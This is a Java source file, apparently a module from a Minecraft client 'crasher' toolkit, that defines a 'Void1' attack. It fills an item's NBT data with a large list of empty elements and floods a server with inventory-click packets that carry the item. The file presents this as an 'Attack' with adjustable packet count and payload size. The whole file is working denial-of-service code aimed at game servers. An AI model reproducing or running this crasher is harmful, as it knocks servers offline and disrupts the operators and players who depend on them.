package us.whitedev.crashers.impl;

import it.unimi.dsi.fastutil.ints.Int2ObjectMap;
import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtList;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import us.whitedev.crashers.Crasher;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

import java.util.List;
import java.util.Locale;

public class Void1 implements Crasher {
    private static final String METHOD_NAME = "Void1";
    private boolean enabled = false;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int size = Integer.parseInt(args[3]);
        String type = args[4].toLowerCase(Locale.ROOT);
        setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + getName(), true);

        Int2ObjectMap<ItemStack> itemMap = new Int2ObjectOpenHashMap<>();
        ItemStack itemStack = new ItemStack(type.equals("normal") ? Items.STRUCTURE_BLOCK : Items.STRUCTURE_VOID);
        itemStack.setNbt(getNBTComponents(size));

        for (int i = 0; i < packets; i++)
            PacketHelper.send(new ClickSlotC2SPacket(0, 0, 1, 1, SlotActionType.PICKUP, itemStack, itemMap));

        setEnabled(false);
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    private NbtCompound getNBTComponents(int size) {
        NbtCompound blockEntityTag = new NbtCompound();
        NbtList elements = new NbtList();
        NbtCompound element = new NbtCompound();
        for (int i = 0; i < size; i++) elements.add(element);
        blockEntityTag.put("CustomElements", elements);
        NbtCompound tag = new NbtCompound();
        tag.put("BlockEntityTag", blockEntityTag);
        return tag;
    }

    @Override public String getName() { return METHOD_NAME; }
    @Override public boolean getEnabled() { return enabled; }
    @Override public void setEnabled(boolean bool) { this.enabled = bool; }
    @Override public String getArgsUsage() { return "packets[100], power[10], type[default]"; }
    @Override public String getDescription() { return "Medium-Size, Big-Size NBT Crasher"; }
    @Override public List<OptionUtil> getOptions() {
        return List.of(
            new OptionUtil("Packets", OptionType.INTEGER),
            new OptionUtil("Size", OptionType.INTEGER),
            new OptionUtil("Type", OptionType.LIST, new String[]{"Normal","Void"})
        );
    }
}
